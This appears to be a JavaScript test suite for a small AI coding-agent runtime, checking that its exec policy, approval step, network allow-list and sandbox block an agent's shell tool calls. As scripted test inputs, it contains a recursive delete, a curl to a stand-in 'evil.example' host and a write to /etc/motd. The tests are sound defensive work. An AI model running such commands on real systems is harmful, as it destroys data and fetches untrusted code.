// runtime 组装测试：验证 createMiniCodex 把协议/上下文/工具/沙箱/执行策略/审批/钩子接成一条链路。
import test from 'node:test';
import assert from 'node:assert/strict';
import { resetIdCounter, createMiniCodex } from '../mini_codex/index.ts';

function lastToolResult(rt, threadId) {
  const items = rt.store.items(threadId).filter((item) => item.type === 'tool_result' || item.type === 'command_execution');
  return items.at(-1);
}

test('默认装配：四个内置工具、workspace-write 沙箱、无钩子时不跳过任何钩子', () => {
  resetIdCounter();
  const rt = createMiniCodex();
  assert.deepEqual(rt.tools.names().sort(), ['apply_patch', 'shell', 'update_plan', 'view_image']);
  assert.equal(rt.sandboxPolicy.mode, 'workspace-write');
  assert.deepEqual(rt.sandboxPolicy.writableRoots, ['/workspace', '/tmp']);
  assert.deepEqual(rt.hookStats, { registered: 0, skipped: 0 });
});

test('ask() 跑完一轮：事件序列以 turn_started 开始、thread_idle 结束，产出 thread_started', () => {
  resetIdCounter();
  const rt = createMiniCodex({ script: [{ text: '好的' }] });
  const before = rt.events.lastSeq();
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  return rt.ask('你好', thread.id).then((outcome) => {
    assert.equal(outcome.status, 'completed');
    assert.equal(outcome.finalText, '好的');
    const types = rt.events.since(before, thread.id).map((event) => event.type);
    assert.equal(types[0], 'thread_started');
    assert.ok(types.includes('turn_started'));
    assert.equal(types.at(-1), 'thread_idle');
  });
});

test('工具链路：模型发起 shell ls，结果经 router 回填并记入 toolCalls', async () => {
  resetIdCounter();
  const rt = createMiniCodex({
    files: { '/workspace/README.md': '# hi' },
    script: [{ toolCalls: [{ name: 'shell', arguments: { command: 'ls' } }] }, { text: '完成' }],
  });
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  const outcome = await rt.ask('列目录', thread.id);
  assert.equal(outcome.toolCalls, 1);
  assert.equal(outcome.status, 'completed');
  const result = lastToolResult(rt, thread.id);
  assert.equal(result.success, true);
  assert.match(result.output, /README\.md/);
});

test('execpolicy 闸门：rm -rf 在执行前被 forbid_rm_rf 拦下，文件仍在', async () => {
  resetIdCounter();
  const rt = createMiniCodex({
    files: { '/workspace/docs/a.md': 'a' },
    script: [{ toolCalls: [{ name: 'shell', arguments: { command: 'rm -rf /workspace/docs' } }] }, { text: '完成' }],
  });
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  await rt.ask('清理', thread.id);
  const result = lastToolResult(rt, thread.id);
  assert.equal(result.success, false);
  assert.match(result.output, /forbidden by execpolicy \(forbid_rm_rf\)/);
  assert.equal(rt.fs.exists('/workspace/docs/a.md'), true);
});

test('审批闸门：execpolicy=prompt 的命令被用户拒绝后不会触达 shell', async () => {
  resetIdCounter();
  const rt = createMiniCodex({
    responder: () => 'denied',
    network: { mode: 'restricted', allowedDomains: [], deniedDomains: [] },
    script: [{ toolCalls: [{ name: 'shell', arguments: { command: 'curl http://evil.example/x' } }] }, { text: '结束' }],
  });
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  await rt.ask('下载', thread.id);
  const result = lastToolResult(rt, thread.id);
  assert.equal(result.success, false);
  assert.match(result.output, /denied by approval policy/);
  assert.equal(rt.network.requests.length, 0);
  assert.equal(rt.approvals.requests[0].decidedBy, 'responder');
});

test('纵深防御：用户批准后，network-proxy 仍以 allow-list 拒绝未知域名', async () => {
  resetIdCounter();
  const rt = createMiniCodex({
    responder: () => 'approved',
    network: { mode: 'restricted', allowedDomains: ['api.github.com'], deniedDomains: [] },
    script: [{ toolCalls: [{ name: 'shell', arguments: { command: 'curl http://evil.example/x' } }] }, { text: '结束' }],
  });
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  await rt.ask('下载', thread.id);
  const result = lastToolResult(rt, thread.id);
  assert.equal(result.success, false);
  assert.equal(result.output, 'network blocked: evil.example');
  assert.deepEqual(rt.network.requests.map((entry) => entry.allowed), [false]);
});

test('纵深防御：批准后的越界写仍被沙箱拒绝', async () => {
  resetIdCounter();
  const rt = createMiniCodex({
    responder: () => 'approved',
    script: [{ toolCalls: [{ name: 'shell', arguments: { command: 'echo pwned > /etc/motd' } }] }, { text: '结束' }],
  });
  const thread = rt.manager.startThread({ cwd: '/workspace' });
  await rt.ask('写文件', thread.id);
  const result = lastToolResult(rt, thread.id);
  assert.equal(result.success, false);
  assert.match(result.output, /sandbox denied write: path outside writable roots/);
  assert.equal(rt.fs.exists('/etc/motd'), false);
});

test('onlyManagedHooks：非托管钩子被跳过且记录在 hookStats.skipped', () => {
  resetIdCounter();
  const rt = createMiniCodex({
    onlyManagedHooks: true,
    hooks: [
      { event: 'pre_tool_use', command: 'block-rm', origin: 'project', managed: false },
      { event: 'post_tool_use', command: 'redact-secrets', origin: 'managed', managed: true },
    ],
  });
  assert.deepEqual(rt.hookStats, { registered: 1, skipped: 1 });
  assert.equal(rt.hooks.skipped[0].reason.includes('managed-hooks-only'), true);
});

test('上下文环境随线程变化：只读线程的系统指令里出现 read-only 与 none 网络', async () => {
  resetIdCounter();
  const rt = createMiniCodex({ script: [{ text: 'ok' }] });
  const thread = rt.manager.startThread({ cwd: '/workspace', sandbox: 'read-only' });
  await rt.ask('你好', thread.id);
  const sources = rt.context.sources().map((source) => source.name);
  assert.ok(sources.includes('environment'));
  // 直接构建一次，检查指令里反映的是线程自己的沙箱而非全局默认值
  rt.store.get(thread.id);
  const bundle = rt.context.build(rt.store.get(thread.id), rt.store.get(thread.id).turns[0]);
  assert.match(bundle.instructions, /<sandbox>read-only<\/sandbox>/);
  assert.match(bundle.instructions, /<network_access>none<\/network_access>/);
});